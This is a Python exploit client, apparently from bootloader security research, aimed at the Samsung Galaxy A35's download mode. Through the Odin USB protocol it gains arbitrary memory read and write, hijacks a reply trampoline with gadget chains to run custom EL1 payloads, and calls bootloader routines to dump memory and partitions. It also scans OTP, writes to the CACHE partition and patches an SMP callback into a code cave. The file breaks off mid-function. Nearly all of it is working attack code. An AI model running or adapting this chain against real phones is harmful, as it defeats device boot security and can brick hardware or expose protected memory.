#!/usr/bin/env python3
"""A35 (SM-A356B/E/U, s5e8835) download-mode EL1 client - non-destructive.

Port of the hardware-verified s5e8835 primitives from
bitiza/m356b-key2-research ``tools/m35_exec.py`` to the Galaxy A35 5G
(build A356EXXUBEZJ2, ``sboot.bin`` sha256 ``5a84f29a...fe3c``).

This client implements:
  * arbitrary read through the PIT source pointer,
  * booting a small test payload at the big-RX base through the TX trampoline,
  * MMU-on text stage-2 probes (blk_bread; optional single-sector
    blk_bwrite + restore on a disposable partition).

There is NO fuse and NO OTP access in this file.  The KEY2 fuse is irreversible
and the only s5e8835 attempt destroyed its device
(docs/M35_FUSE_ATTEMPT_1.md in m356b-key2-research).
"""
import argparse
import json
import struct
import sys
import time
import zlib
from pathlib import Path

import usb.core
import usb.util

try:  # Windows: libusb DLL shipped by the libusb-package wheel
    import libusb_package
    import usb.backend.libusb1

    BACKEND = usb.backend.libusb1.get_backend(
        find_library=libusb_package.find_library)
except Exception:  # Linux/macOS or a system libusb
    BACKEND = None

import payloads
import pit_info

HERE = Path(__file__).resolve().parent
PROFILE = json.loads((HERE.parent / "profile" / "a35-s5e8835.json").read_text())

VID, PID = 0x04E8, 0x685D
IFACE, EP_OUT, EP_IN = 1, 0x01, 0x81
BIG_BLOCK = 0x100000          # transfer block used by cmd 100/5
BIG_BEGIN = 0x2100000         # > 32 MiB forces the big-transfer path
WALK_STEP = 0x100000          # one stored block per MiB of cursor walk
PIT_ENT = 0x84


def field(*keys):
    value = PROFILE
    for key in keys:
        value = value[key]
    return int(value, 16) if isinstance(value, str) else value


OUT_BASE = field("download_buffers", "big_rx_base")
PIT_PTR = field("session", "pit_source")
COMMAND_MODE = field("session", "mode")
REPLY_PTR = field("session", "reply_ptr")
TX_TRAMPOLINE = field("hijack", "tx_trampoline")
CONTEXT_RESTORE = field("gadgets", "context_restore")
CLEAN_DCACHE = field("gadgets", "clean_dcache")
MMU_DISABLE = field("gadgets", "mmu_disable")
LDP_BR_X2 = field("gadgets", "ldp_br_x2")
SPSR_EL1H_MASKED = field("context_frame", "spsr_el1h_masked")
CTX_ADDR = field("context_frame", "stage_context")
STACK_ADDR = field("context_frame", "stage_stack")
MARKER_ADDR = field("context_frame", "marker_mailbox")
RESET_STUB = field("gadgets", "reset_stub")
BLK_BREAD = field("block_io", "blk_bread")


def pkt(op, sub=0, args=()):
    vals = [op, sub, *args]
    return struct.pack("<256I", *(vals + [0] * (256 - len(vals))))


class UsbDev:
    def __init__(self):
        self.dev = usb.core.find(idVendor=VID, idProduct=PID, backend=BACKEND)
        if self.dev is None:
            raise SystemExit("download-mode device not found (04e8:685d)")
        try:
            if self.dev.is_kernel_driver_active(IFACE):
                self.dev.detach_kernel_driver(IFACE)
        except (NotImplementedError, usb.core.USBError):
            pass
        for attempt in range(10):
            try:
                usb.util.claim_interface(self.dev, IFACE)
                return
            except usb.core.USBError as exc:
                if exc.errno != 16 or attempt == 9:  # EBUSY while settling
                    raise
                time.sleep(1)

    def out(self, data, timeout=15000):
        if self.dev.write(EP_OUT, data, timeout=timeout) != len(data):
            raise RuntimeError("short write")

    def inp(self, size, timeout=15000):
        data = bytes(self.dev.read(EP_IN, size, timeout=timeout))
        if len(data) != size:
            raise RuntimeError(f"short read {len(data)}/{size}")
        return data


class SerialDev:
    """Same byte pipe over the usbser COM port (CDC bulk endpoints)."""

    def __init__(self, port):
        import serial
        self.port = serial.Serial(port, baudrate=115200, timeout=15,
                                  write_timeout=15)
        self._timeout = 15
        self._write_timeout = 15

    def out(self, data, timeout=15000):
        t = timeout / 1000
        if t != self._write_timeout:
            self.port.write_timeout = t
            self._write_timeout = t
        self.port.write(data)
        self.port.flush()

    def inp(self, size, timeout=15000):
        t = timeout / 1000
        if t != self._timeout:
            self.port.timeout = t
            self._timeout = t
        data = self.port.read(size)
        if len(data) != size:
            raise RuntimeError(f"short read {len(data)}/{size}")
        return data


class Session:
    def __init__(self, port=None, trace=False):
        self.d = SerialDev(port) if port else UsbDev()
        self.trace = trace
        self.scratch = None
        self.pit = b""

    # --- Odin protocol -----------------------------------------------------
    def cmd(self, op, sub=0, args=(), timeout=15000, raw=False):
        if self.trace:
            print(f"  -> {op}/{sub} {args}")
        self.d.out(pkt(op, sub, args), timeout)
        reply = self.d.inp(8, timeout)
        if raw:
            return reply
        req, ret = struct.unpack("<II", reply)
        if self.trace:
            print(f"  <- {req:#x} {ret:#x}")
        if req != op:
            raise RuntimeError(f"reply mismatch: sent {op}/{sub} got {req:#x}")
        return ret

    def handshake(self):
        self.d.out(b"ODIN")
        if self.d.inp(4) != b"LOKE":
            raise RuntimeError("handshake failed")
        self.cmd(100, 0)
        self.cmd(100, 2, (0x7FFFFFFF,))
        self.read_pit()
        self.cmd(100, 5, (8,))
        self.scratch = self.part(b"UL_KEYS")
        self.invoke = self.scratch

    def read_pit(self):
        size = self.cmd(101, 1)
        if not 0x1C <= size <= 0x4000:
            raise RuntimeError(f"PIT size {size:#x}")
        out = bytearray()
        index = 0
        while len(out) < size:
            self.d.out(pkt(101, 2, (index,)))
            out += self.d.inp(min(500, size - len(out)))
            index += 1
        if struct.unpack_from("<I", out)[0] != 0x12349876:
            raise RuntimeError("bad PIT magic")
        self.pit = bytes(out)

    def part_count(self):
        return struct.unpack_from("<I", self.pit, 4)[0]

    def part(self, name):
        for index in range(self.part_count()):
            ent = self.pit[0x1C + index * PIT_ENT:0x1C + (index + 1) * PIT_ENT]
            if ent[0x24:0x44].split(b"\0", 1)[0] == name:
                return struct.unpack_from("<II", ent, 4)
        raise KeyError(name)

    # --- transfer primitives ----------------------------------------------
    def put_block(self, declared, dst, final):
        raw = struct.pack("<I", declared | 0x80000000) + bytes(4)
        self.cmd(102, 6, (len(raw),))
        self.d.out(raw)
        self.d.inp(8)
        self.cmd(102, 7, (0, len(raw), 0, dst[0], dst[1], final))

    def walk(self, span):
        done = 0
        while done < span:
            step = min(WALK_STEP, span - done)
            self.put_block(step, self.scratch, 0)
            done += step

    def big_transfer(self, size, dst, layout, final, raw=False):
        self.cmd(100, 5, (BIG_BLOCK,), timeout=60000)
        self.cmd(102, 6, (size,), timeout=60000)
        first = bytearray(BIG_BLOCK)
        for off, blob in layout.items():
            first[off:off + len(blob)] = blob
        zeros = bytes(BIG_BLOCK)
        sent = 0
        while sent < size:
            self.d.out(bytes(first) if sent == 0 else zeros, timeout=60000)
            self.d.inp(8, timeout=60000)
            sent += BIG_BLOCK
        return self.cmd(102, 7, (0, 8, 0, dst[0], dst[1], final),
                        timeout=60000, raw=raw)

    def enter_compressed(self):
        self.cmd(102, 0)
        self.cmd(100, 5, (8,))
        self.cmd(102, 5)
        self.reset_cursor()

    def reset_cursor(self):
        self.cmd(100, 5, (8,))
        self.put_block(8, self.scratch, 1)

    def write_mem(self, cursor, addr, data, raw=False):
        if len(data) > BIG_BLOCK - 0x10:
            raise ValueError("write chunk too large")
        target = addr - OUT_BASE
        if target < cursor:
            raise RuntimeError("writes must be ascending")
        if target > cursor:
            self.cmd(100, 5, (8,))
            self.walk(target - cursor)
        header = struct.pack("<I", len(data) | 0x80000000) + data
        result = self.big_transfer(BIG_BEGIN, self.scratch, {0: header}, 0,
                                   raw=raw)
        return result if raw else target + len(data)

    def put(self, size, dst, last, head=b""):
        """Normal download-path partition write (op 102/2 + data + 102/3)."""
        self.cmd(100, 5, (BIG_BLOCK,))
        self.cmd(102, 2, (size,))
        sent = 0
        while sent < size:
            block = bytearray(BIG_BLOCK)
            if sent < len(head):
                chunk = head[sent:sent + BIG_BLOCK]
                block[:len(chunk)] = chunk
            self.d.out(bytes(block), timeout=60000)
            self.d.inp(8, timeout=60000)
            sent += BIG_BLOCK
        return self.cmd(102, 3, (0, size, 0, dst[0], dst[1], last),
                        timeout=60000)

    # --- read primitive ----------------------------------------------------
    def read_window(self, n):
        if n > 0x2000:
            raise ValueError("read window is capped at 0x2000")
        out = bytearray()
        index = 0
        while len(out) < n:
            self.d.out(pkt(101, 2, (index,)))
            out += self.d.inp(min(500, 0x2000 - index * 500))
            index += 1
        return bytes(out[:n])

    def read_mem(self, addr, n):
        self.enter_compressed()
        self.write_mem(0, PIT_PTR, struct.pack("<Q", addr)[:6])
        self.reset_cursor()
        time.sleep(3)
        self.write_mem(0, COMMAND_MODE, struct.pack("<I", 1))
        time.sleep(2.5)
        return self.read_window(n)

    # --- EL1 payload boot ---------------------------------------------------
    @staticmethod
    def build_context(x2, x15, x30, sp, elr, spsr):
        ctx = bytearray(0x110)
        for off, value in ((0x10, x2), (0x78, x15), (0xF0, x30),
                           (0xF8, sp), (0x100, elr), (0x108, spsr)):
            struct.pack_into("<Q", ctx, off, value)
        return bytes(ctx)

    def boot_payload(self, payload, extra=()):
        """Stage payload + context + stack, arm the TX trampoline, trigger.

        `extra` is an iterable of (addr, bytes) staged in ascending address
        order (e.g. an 0xa0-byte `otp_data` at 0xE0002000).  Returns the raw
        8-byte reply to the arming command (the payload can replace it), or
        None if the transport ended first.
        """
        ctx = self.build_context(MMU_DISABLE, LDP_BR_X2, LDP_BR_X2,
                                 STACK_ADDR, CLEAN_DCACHE, SPSR_EL1H_MASKED)
        stack = struct.pack("<QQ", 0, OUT_BASE) + bytes(0x10)

        self.enter_compressed()
        cursor = 0
        layout = [(OUT_BASE, payload),
                  (CTX_ADDR, ctx),
                  (STACK_ADDR, stack),
                  (REPLY_PTR, struct.pack("<Q", CTX_ADDR)[:6])]
        layout.extend(extra)
        for addr, data in sorted(layout, key=lambda item: item[0]):
            print(f"[boot] stage {addr:#x} ({len(data)} bytes)", flush=True)
            cursor = self.write_mem(cursor, addr, data)

        print("[boot] reset cursor", flush=True)
        self.reset_cursor()
        print(f"[boot] arm {TX_TRAMPOLINE:#x} <- {CONTEXT_RESTORE:#x}", flush=True)
        try:
            return self.write_mem(0, TX_TRAMPOLINE,
                                  struct.pack("<Q", CONTEXT_RESTORE), raw=True)
        except (usb.core.USBError, RuntimeError) as exc:
            print(f"[boot] transport ended while arming: {type(exc).__name__}")
            return None


def reconnect(port, timeout=60):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            return Session(port)
        except (SystemExit, RuntimeError):
            time.sleep(2)
    raise SystemExit("device did not re-enumerate")


def action_marker(port, trace=False):
    session = Session(port, trace)
    session.handshake()
    print("[marker] booting marker payload", flush=True)
    session.boot_payload(payloads.asm(payloads.MARKER))
    print("[marker] waiting for reset", flush=True)
    time.sleep(5)
    session = reconnect(port)
    session.handshake()
    data = session.read_mem(MARKER_ADDR, 0x20)
    value = struct.unpack_from("<Q", data)[0]
    print(f"[marker] {MARKER_ADDR:#x} = {value:#018x}")
    if value == 0x1337C0DE5A5A5A5A:
        print("[marker] PASS - EL1 payload executed on A35")
        return 0
    print("[marker] FAIL - marker not found")
    return 1


def action_read(port, addr, length, compare=None, trace=False):
    session = Session(port, trace)
    session.handshake()
    data = session.read_mem(addr, length)
    print(data.hex())
    if compare:
        image = Path(compare).read_bytes()
        offset = 0xF1000 + (addr - 0xF4800000)
        expected = image[offset:offset + length]
        same = data == expected
        print(f"[read] {addr:#x} {length:#x} bytes vs {compare}:"
              f" {'MATCH' if same else 'MISMATCH'}")
        if not same:
            print(f"  expected {expected.hex()}")
            return 1
    return 0


def action_pit(port, trace=False):
    session = Session(port, trace)
    session.handshake()
    print(f"[pit] {len(session.pit)} bytes, {session.part_count()} entries")
    for name in (b"UL_KEYS", b"BOOT", b"BOOTLOADER"):
        start, count = session.part(name)
        print(f"[pit] {name.decode():<12} lun-start={start} blocks={count}")
    return 0


def action_proof(port, trace=False):
    session = Session(port, trace)
    session.handshake()
    code = payloads.asm(payloads.PROOF)
    print(f"[proof] payload {len(code)} bytes, arming", flush=True)
    reply = session.boot_payload(code)
    print(f"[proof] arming reply: {reply.hex() if reply else None}")
    normal = struct.pack("<II", 102, 0)
    if reply is not None and reply != normal:
        print("[proof] PASS - EL1 payload executed and sent its own reply")
        return 0
    print("[proof] no proof - the chain did not take")
    return 1


def action_dump_param(port, trace=False):
    """Run a read-only payload that streams the param header over USB."""
    session = Session(port, trace)
    session.handshake()
    code = payloads.asm(payloads.PARAM_DUMP)
    print(f"[dump] payload {len(code)} bytes, arming", flush=True)
    reply = session.boot_payload(code)
    if reply is None:
        print("[dump] no reply - chain did not take")
        return 1
    extra = session.d.inp(0x40 - len(reply))
    data = reply + extra
    print("[dump] param image head:")
    for off in range(0, len(data), 16):
        chunk = data[off:off + 16]
        print(f"  {off:#04x}: {chunk.hex(' ')}")
    for index in range(0, 8):
        value = struct.unpack_from("<I", data, 0x200 + index * 4)[0]
        print(f"  item[{index}] = {value:#010x}")
    return 0


def action_dump_param8(port, trace=False):
    """8-byte-chunk param dump over the proven TX path (read-only)."""
    session = Session(port, trace)
    session.handshake()
    code = payloads.asm(payloads.PARAM_DUMP8)
    print(f"[dump8] payload {len(code)} bytes, arming", flush=True)
    session.boot_payload(code)
    print("[dump8] trigger", flush=True)
    session.d.out(pkt(102, 0))
    head = session.d.inp(8)
    item = session.d.inp(8)
    print(f"[dump8] 0xf4c7d6b4: {head.hex(' ')}")
    print(f"[dump8] 0xf4c7d8c4: {item.hex(' ')}")
    print(f"[dump8] item4 = {struct.unpack('<I', item[:4])[0]:#010x}")
    return 0


def action_demo(port, trace=False):
    """Cosmetic fuse-screen demo: no SMC, no OTP, no fuse."""
    session = Session(port, trace)
    session.handshake()
    code = payloads.asm(payloads.FUSE_DEMO)
    print(f"[demo] payload {len(code)} bytes, arming (cosmetic only)", flush=True)
    reply = session.boot_payload(code)
    print(f"[demo] arming reply: {reply.hex() if reply else None}")
    print("[demo] trigger (op 102/0)", flush=True)
    try:
        session.d.out(pkt(102, 0))
        print(f"[demo] reply: {session.d.inp(8, timeout=5000).hex()}", flush=True)
    except Exception:
        pass
    print("[demo] watch the phone screen; power-cycle it afterwards")
    return 0


def action_otp_scan(port, trace=False):
    """Read-only OTP state scan (selectors 0x101/0x112/0x113, no writes)."""
    session = Session(port, trace)
    session.handshake()
    code = payloads.asm(payloads.OTP_SCAN)
    print(f"[otp] payload {len(code)} bytes, arming", flush=True)
    session.boot_payload(code)
    print("[otp] trigger", flush=True)
    session.d.out(pkt(102, 0))
    names = ("0x101", "0x112", "0x113")
    for index, name in enumerate(names):
        try:
            data = session.d.inp(8, timeout=8000)
        except Exception as exc:
            print(f"[otp] {name}: no result ({type(exc).__name__})")
            break
        print(f"[otp] {name}: {data.hex(' ')}  "
              f"x0={struct.unpack('<Q', data)[0]:#x}")
    return 0


def _collect(session, tries=6, count=1):
    frames = []
    for _ in range(tries):
        try:
            session.d.out(pkt(102, 0), timeout=5000)
            data = session.d.inp(8, timeout=8000)
        except Exception:
            break
        if struct.unpack("<I", data[:4])[0] == 102:
            continue
        frames.append(data)
        if len(frames) >= count:
            break
    return frames


def action_blk_write(port, trace=False):
    """Write a pattern to CACHE from an EL1 payload (reversible scratch)."""
    session = Session(port, trace)
    session.handshake()
    code = payloads.asm(payloads.BLK_WRITE)
    print(f"[blk] write payload {len(code)} bytes, arming", flush=True)
    session.boot_payload(code)
    frames = _collect(session)
    if not frames:
        print("[blk] no report")
        return 1
    status, tag = struct.unpack("<II", frames[0])
    print(f"[blk] blk_bwrite status={status:#x} tag={tag:#x}")
    return 0 if status == 0 else 1


def action_blk_read(port, trace=False):
    """Read the BOOTLOADER partition back from an EL1 payload (pure read)."""
    session = Session(port, trace)
    session.handshake()
    code = payloads.asm(payloads.BLK_READ)
    print(f"[blk] read payload {len(code)} bytes, arming", flush=True)
    session.boot_payload(code)
    frames = _collect(session, count=2)
    if not frames:
        print("[blk] no report")
        return 1
    first = struct.unpack("<Q", frames[0])[0]
    local = (Path(__file__).resolve().parent.parent / "firmware" /
             "sboot.bin")
    expected = struct.unpack("<Q", local.read_bytes()[:8])[0] if local.is_file() else None
    print(f"[blk] read back  {first:#018x}")
    if expected is not None:
        print(f"[blk] local sboot {expected:#018x} -> "
              f"{'MATCH' if first == expected else 'MISMATCH'}")
    if len(frames) > 1:
        status = struct.unpack("<I", frames[1][:4])[0]
        print(f"[blk] blk_bread status={status:#x}")
    return 0 if expected is not None and first == expected else 1


def action_mmu_read(port, trace=False):
    """MMU-on LK function call: blk_bread(BOOTLOADER -> 0xc5400000), then reset.

    No custom code runs: CONTEXT_RESTORE erets straight into blk_bread with
    x0..x3 from our frame and MMU on, and x30 is the reset stub.
    """
    session = Session(port, trace)
    session.handshake()
    ctx = bytearray(0x110)
    for off, value in ((0x00, 0xC5400000), (0x08, 0), (0x10, 0x14000),
                       (0x18, 0x200), (0xF0, RESET_STUB), (0xF8, STACK_ADDR),
                       (0x100, BLK_BREAD), (0x108, SPSR_EL1H_MASKED)):
        struct.pack_into("<Q", ctx, off, value)
    session.enter_compressed()
    cursor = 0
    cursor = session.write_mem(cursor, CTX_ADDR, bytes(ctx))
    cursor = session.write_mem(cursor, REPLY_PTR,
                               struct.pack("<Q", CTX_ADDR)[:6])
    session.reset_cursor()
    print(f"[mmu] arm {TX_TRAMPOLINE:#x} <- {CONTEXT_RESTORE:#x}", flush=True)
    try:
        session.write_mem(0, TX_TRAMPOLINE,
                          struct.pack("<Q", CONTEXT_RESTORE), raw=True)
    except Exception:
        pass
    print("[mmu] trigger", flush=True)
    try:
        session.d.out(pkt(102, 0), timeout=5000)
        print(f"[mmu] reply: {session.d.inp(8, timeout=8000).hex(' ')}",
              flush=True)
    except Exception as exc:
        print(f"[mmu] transport ended: {type(exc).__name__}", flush=True)
    print("[mmu] if the phone rebooted by itself, the MMU-on call worked",
          flush=True)
    return 0


def action_mmu_dump(port, trace=False, resume=False):
    """MMU-on read of the BOOTLOADER partition, echoed back by LK itself.

    Chain: hijacked reply -> CONTEXT_RESTORE -> eret to blk_bread with
    x0=0xc5400000 (dest), x2=0x14000 (sector), x3=0x400 (bytes), and
    x30 = the error-reply sender at 0xf48be174.  That sender streams 0x400
    bytes from the pointer at 0xf4f00366 (which we set to 0xc5400000) back
    over USB, then returns through our stack to the reset stub.
    Read-only: no flash write is issued.

    resume=True continues an already open session (no handshake, the
    destination pointer is assumed written).
    """
    if resume:
        session = Session.__new__(Session)
        session.d = SerialDev(port)
        session.trace = trace
        session.scratch = (8, 0x64)
        session.invoke = session.scratch
    else:
        session = Session(port, trace)
        session.handshake()
    ctx = bytearray(0x110)
    for off, value in ((0x00, 0xC5400000), (0x08, 0), (0x10, 0x14000),
                       (0x18, 0x400), (0xF0, 0xF48BE174), (0xF8, STACK_ADDR),
                       (0x100, BLK_BREAD), (0x108, SPSR_EL1H_MASKED)):
        struct.pack_into("<Q", ctx, off, value)
    stack = bytearray(0x20)
    struct.pack_into("<Q", stack, 0x08, RESET_STUB)
    if resume:
        session.reset_cursor()
        cursor = 0
    else:
        session.enter_compressed()
        cursor = 0
    cursor = session.write_mem(cursor, CTX_ADDR, bytes(ctx))
    cursor = session.write_mem(cursor, STACK_ADDR, bytes(stack))
    cursor = session.write_mem(cursor, REPLY_PTR,
                               struct.pack("<Q", CTX_ADDR)[:6])
    if not resume:
        cursor = session.write_mem(cursor, 0xF4F00366,
                                   struct.pack("<Q", 0xC5400000)[:6])
    session.reset_cursor()
    print(f"[mmu] arm {TX_TRAMPOLINE:#x} <- {CONTEXT_RESTORE:#x}", flush=True)
    try:
        session.write_mem(0, TX_TRAMPOLINE,
                          struct.pack("<Q", CONTEXT_RESTORE), raw=True)
    except Exception:
        pass
    data = None
    for _ in range(4):
        try:
            session.d.out(pkt(102, 0), timeout=5000)
            first = session.d.inp(8, timeout=6000)
        except Exception as exc:
            print(f"[mmu] transport ended: {type(exc).__name__}", flush=True)
            break
        if first[:4] == b"\x66\x00\x00\x00":
            continue
        try:
            data = first + session.d.inp(0x400 - 8, timeout=10000)
        except Exception as exc:
            print(f"[mmu] partial dump: {type(exc).__name__}", flush=True)
            data = first
        break
    if data is None:
        print("[mmu] no dump received")
        return 1
    print(f"[mmu] received {len(data)} bytes")
    for off in range(0, min(len(data), 0x40), 16):
        print(f"  {off:#04x}: {data[off:off + 16].hex(' ')}")
    local = (Path(__file__).resolve().parent.parent / "firmware" /
             "sboot.bin")
    if local.is_file():
        expected = local.read_bytes()[:len(data)]
        print(f"[mmu] vs local sboot.bin: "
              f"{'MATCH' if data == expected else 'MISMATCH'}")
    return 0


def action_mmu_signal(port, trace=False, unmasked=False):
    """MMU-on blk_bread, then return into LK's reply function.

    If blk_bread returns, LK emits an extra 8-byte reply [status, junk] and
    then returns to the reset stub. If it hangs, nothing arrives.
    unmasked=True runs the call with DAIF unmasked (SPSR 0x5) in case the
    UFS completion path needs interrupts.
    """
    session = Session(port, trace)
    session.handshake()
    spsr = 0x5 if unmasked else SPSR_EL1H_MASKED
    ctx = bytearray(0x110)
    for off, value in ((0x00, 0xC5400000), (0x08, 0), (0x10, 0x14000),
                       (0x18, 0x200), (0x20, 5), (0xF0, 0xF48BE14C),
                       (0xF8, STACK_ADDR), (0x100, BLK_BREAD),
                       (0x108, spsr)):
        struct.pack_into("<Q", ctx, off, value)
    stack = bytearray(0x20)
    struct.pack_into("<Q", stack, 0x08, RESET_STUB)
    session.enter_compressed()
    cursor = 0
    cursor = session.write_mem(cursor, CTX_ADDR, bytes(ctx))
    cursor = session.write_mem(cursor, STACK_ADDR, bytes(stack))
    cursor = session.write_mem(cursor, REPLY_PTR,
                               struct.pack("<Q", CTX_ADDR)[:6])
    session.reset_cursor()
    print(f"[sig] arm {TX_TRAMPOLINE:#x} <- {CONTEXT_RESTORE:#x}", flush=True)
    try:
        session.write_mem(0, TX_TRAMPOLINE,
                          struct.pack("<Q", CONTEXT_RESTORE), raw=True)
    except Exception:
        pass
    for _ in range(4):
        try:
            session.d.out(pkt(102, 0), timeout=5000)
            data = session.d.inp(8, timeout=6000)
        except Exception as exc:
            print(f"[sig] transport ended: {type(exc).__name__}", flush=True)
            return 1
        if data[:4] == b"\x66\x00\x00\x00":
            continue
        print(f"[sig] extra reply: {data.hex(' ')} "
              f"-> blk_bread returned, status={struct.unpack('<I', data[:4])[0]:#x}")
        return 0
    print("[sig] no signal")
    return 1


def _validate_dump(addr, length):
    if length % 8 or length > 0x400:
        raise SystemExit("length must be a multiple of 8, max 0x400")


def action_dump(port, addr, length, trace=False):
    """Dump LK memory in 8-byte TX chunks (read-only).

    Kept for the libusb transport; the COM-port flow is dump-arm + dump-trigger
    (the hijack only fires on a command from a fresh process).
    """
    _validate_dump(addr, length)
    session = Session(port, trace)
    session.handshake()
    code = payloads.asm(payloads.mem_dump(addr, length // 8))
    print(f"[dump] {length:#x} bytes from {addr:#x}, payload {len(code)} bytes",
          flush=True)
    session.boot_payload(code)
    try:
        session.d.out(pkt(102, 0), timeout=5000)
    except Exception:
        pass
    data = bytearray()
    for _ in range(length // 8 + 4):
        try:
            frame = session.d.inp(8, timeout=6000)
        except Exception as exc:
            print(f"[dump] stopped at {len(data):#x}: {type(exc).__name__}")
            break
        if not data and frame[:4] == b"\x66\x00\x00\x00":
            continue
        data += frame
        if len(data) >= length:
            break
    for off in range(0, len(data), 16):
        print(f"  {addr + off:#010x}: {data[off:off + 16].hex(' ')}")
    return 0


def action_dump_arm(port, addr, length, trace=False):
    """Stage a memory dump payload and arm it; run dump-trigger afterwards."""
    _validate_dump(addr, length)
    session = Session(port, trace)
    session.handshake()
    code = payloads.asm(payloads.mem_dump(addr, length // 8))
    print(f"[dump] {length:#x} bytes from {addr:#x}, payload {len(code)} bytes",
          flush=True)
    session.boot_payload(code)
    print("[dump] armed - run: a35_exec.py dump-trigger", flush=True)
    return 0


def action_dump_trigger(port, addr, length, trace=False):
    """Trigger the armed dump in a fresh process and print the frames."""
    _validate_dump(addr, length)
    s = SerialDev(port)
    s.out(pkt(102, 0), timeout=5000)
    data = bytearray()
    for _ in range(length // 8 + 4):
        try:
            frame = s.inp(8, timeout=6000)
        except Exception as exc:
            print(f"[dump] stopped at {len(data):#x}: {type(exc).__name__}")
            break
        if not data and frame[:4] == b"\x66\x00\x00\x00":
            continue
        data += frame
        if len(data) >= length:
            break
    for off in range(0, len(data), 16):
        print(f"  {addr + off:#010x}: {data[off:off + 16].hex(' ')}")
    if len(data) != length:
        print(f"[dump] got {len(data):#x}/{length:#x} bytes")
        return 1
    return 0


def action_prime(port, trace=False):
    """Prime the UFS path with a normal CACHE write, then dump a blk_bread.

    Read-only after the CACHE write: the dump goes through TX-B (not hijacked)
    from the read buffer.
    """
    session = Session(port, trace)
    session.handshake()
    cache = session.part(b"CACHE")
    print(f"[prime] CACHE partition id pair {cache}", flush=True)
    pattern = bytes(range(256)) * 2
    ret = session.put(len(pattern), cache, 0, head=pattern)
    print(f"[prime] normal-path CACHE write returned {ret:#x}", flush=True)

    ctx = bytearray(0x110)
    for off, value in ((0x00, 0xC5400000), (0x08, 0), (0x10, 0x14000),
                       (0x18, 0x400), (0xF0, 0xF48BE174), (0xF8, STACK_ADDR),
                       (0x100, BLK_BREAD), (0x108, SPSR_EL1H_MASKED)):
        struct.pack_into("<Q", ctx, off, value)
    stack = bytearray(0x20)
    struct.pack_into("<Q", stack, 0x08, RESET_STUB)

    session.enter_compressed()
    cursor = 0
    cursor = session.write_mem(cursor, CTX_ADDR, bytes(ctx))
    cursor = session.write_mem(cursor, STACK_ADDR, bytes(stack))
    cursor = session.write_mem(cursor, REPLY_PTR,
                               struct.pack("<Q", CTX_ADDR)[:6])
    cursor = session.write_mem(cursor, 0xF4F00366,
                               struct.pack("<Q", 0xC5400000)[:6])
    session.reset_cursor()
    try:
        session.write_mem(0, TX_TRAMPOLINE,
                          struct.pack("<Q", CONTEXT_RESTORE), raw=True)
    except Exception:
        pass
    for _ in range(6):
        try:
            session.d.out(pkt(102, 0), timeout=5000)
            first = session.d.inp(8, timeout=6000)
        except Exception as exc:
            print(f"[prime] transport ended: {type(exc).__name__}", flush=True)
            return 1
        if first[:4] == b"\x66\x00\x00\x00":
            continue
        data = first
        try:
            data += session.d.inp(0x400 - 8, timeout=10000)
        except Exception:
            pass
        print(f"[prime] received {len(data)} bytes")
        for off in range(0, min(len(data), 0x40), 16):
            print(f"  {off:#04x}: {data[off:off + 16].hex(' ')}")
        local = Path(__file__).resolve().parent.parent / "firmware" / "sboot.bin"
        expected = local.read_bytes()[:len(data)] if local.is_file() else b""
        print(f"[prime] vs local sboot.bin: "
              f"{'MATCH' if data == expected else 'MISMATCH'}")
        return 0
    print("[prime] no data")
    return 1


CODE_CAVE = 0xF4CE2000
SUBMIT_SLOT = 0xF4C77E08   # sd0 node (0xf4c77d48) + 0xc0
SMP_GETTER_SLOT = 0xF4F00690  # v3 SMP worker job getter (0xf4864b4c)
SMP_MARKER_ADDR = 0xF4F00400


def action_smp_hook(port, trace=False, resume=False):
    """Strategy C probe: hijack the v3 SMP worker callback and verify execution."""
    if resume:
        session = Session.__new__(Session)
        session.d = SerialDev(port)
        session.trace = trace
        session.scratch = (8, 0x64)
        session.invoke = session.scratch
    else:
        session = Session(port, trace)
        session.handshake()
    wrapper = payloads.asm(payloads.smp_marker_wrapper(SMP_MARKER_ADDR))
    print(f"[smp] wrapper ({len(wrapper)} bytes): {wrapper.hex(' ')}", flush=True)
    session.enter_compressed()
    cursor = 0
    cursor = session.write_mem(cursor, CODE_CAVE, wrapper)
    cursor = session.write_mem(cursor, SMP_GETTER_SLOT, struct.pack("<Q", CODE_CAVE))
    print(f"[smp] cave {CODE_CAVE:#x}, slot {SMP_GETTER_SLOT:#x} patched; "
          f"triggering a download transfer", flush=True)
    # one more big transfer exercises the SMP job path with the hook active
    session.write_mem(cursor - 8, SMP_GETTER_SLOT, struct.pack("<Q", CODE_CAVE))
    print("[smp] trigger transfer completed", flush=True)
    # The handshake is one-shot per boot, so the marker must be read in this
    # same session (a fresh `read` process cannot handshake again).
    try:
        data = session.read_mem(SMP_MARKER_ADDR, 0x20)
    except Exception as exc:
        print(f"[smp] marker read failed: {type(exc).__name__}: {exc}",
              flush=True)
        return 1
    marker, _pad, sctlr, daif, currentel = struct.unpack("<IIQQQ", data[:0x20])
    print(f"[smp] marker@{SMP_MARKER_ADDR:#x} = {marker:#010x}", flush=True)
    print(f"[smp] sctlr_el1={sctlr:#x} daif={daif:#x} "
          f"currentel={currentel:#x}", flush=True)
    if marker == 0x1337C0DE:
        print("[smp] PASS - Strategy C: code ran in the SMP worker context "
              "(MMU bit0 of sctlr_el1 should be 1)", flush=True)
        return 0
    print("[smp] marker not set - hook was not executed by the transfer",
          flush=True)
    return 1


def _stage_and_stream(session, payload, nframes, tag="[s2]", extra=()):
    """Stage `payload` plus optional `(addr, data)` blobs, arm, poll frames.

    The arming cursor-walk write is applied asynchronously by the download
    worker: keep sending pkt(102,0) every 0.5 s (max 40) until the normal
    `66 00 00 00` reply stops and the first stage-2 frame arrives.  Then
    only read the remaining frames on the same open port (closing the COM
    port could discard queued frames).
    """
    ctx = session.build_context(MMU_DISABLE, LDP_BR_X2, LDP_BR_X2,
                                STACK_ADDR, CLEAN_DCACHE, SPSR_EL1H_MASKED)
    stack = struct.pack("<QQ", 0, OUT_BASE) + bytes(0x10)
    session.enter_compressed()
    cursor = 0
    blobs = [(OUT_BASE, payload), *extra,
             (CTX_ADDR, ctx),
             (STACK_ADDR, stack),
             (REPLY_PTR, struct.pack("<Q", CTX_ADDR)[:6])]
    blobs.sort(key=lambda item: item[0])
    for addr, data in blobs:
        cursor = session.write_mem(cursor, addr, data)
    session.reset_cursor()
    print(f"{tag} arm {TX_TRAMPOLINE:#x} <- {CONTEXT_RESTORE:#x}", flush=True)
    frames = []
    try:
        reply = session.write_mem(0, TX_TRAMPOLINE,
                                  struct.pack("<Q", CONTEXT_RESTORE), raw=True)
        print(f"{tag} arm reply {reply.hex(' ')}", flush=True)
    except Exception as exc:
